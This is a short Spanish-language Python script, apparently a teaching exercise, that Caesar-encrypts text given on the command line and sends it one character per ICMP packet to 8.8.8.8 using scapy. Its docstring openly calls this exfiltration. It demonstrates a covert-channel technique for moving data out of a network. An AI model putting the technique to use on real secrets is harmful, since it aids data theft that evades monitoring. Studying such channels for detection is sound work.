"""
Script integrado: cifra un texto con César y lo exfiltra por ICMP a 8.8.8.8
Uso: sudo python3 cesar_icmp.py <texto> <desplazamiento>
"""

import sys
import os
from scapy.all import ICMP, IP, sr1, send
import time

def cifrado_cesar(texto, desplazamiento):
    resultado = ""
    for caracter in texto:
        if caracter.isalpha():
            base = ord('A') if caracter.isupper() else ord('a')
            resultado += chr((ord(caracter) - base + desplazamiento) % 26 + base)
        else:
            resultado += caracter
    return resultado

def mostrar_ping_real(destino):
    print(f"\n--- Ping real a {destino} ---")
    respuesta = sr1(IP(dst=destino)/ICMP(), timeout=2, verbose=0)
    if respuesta:
        respuesta.show()
    else:
        print("No se recibió respuesta al ping real.")

def enviar_paquetes_icmp(texto, destino):
    print(f"\n--- Enviando caracteres como paquetes ICMP a {destino} ---")
    for i, caracter in enumerate(texto):
        paquete = IP(dst=destino)/ICMP()/caracter.encode()
        print(f"\nPaquete {i+1} (caracter: '{caracter}'):")
        paquete.show()
        send(paquete, verbose=0)
        time.sleep(0.2)

def main():
    if os.geteuid() != 0:
        print("Este programa debe ejecutarse como root (sudo).")
        sys.exit(1)
    if len(sys.argv) != 3:
        print("Uso: sudo python3 cesar_icmp.py <texto> <desplazamiento>")
        sys.exit(1)
    texto = sys.argv[1]
    try:
        desplazamiento = int(sys.argv[2])
    except ValueError:
        print("El desplazamiento debe ser un número entero.")
        sys.exit(1)
    destino = "8.8.8.8"
    texto_cifrado = cifrado_cesar(texto, desplazamiento)
    print(f"Texto cifrado: {texto_cifrado}")
    mostrar_ping_real(destino)
    enviar_paquetes_icmp(texto_cifrado, destino)
    mostrar_ping_real(destino)

if __name__ == "__main__":
    main()
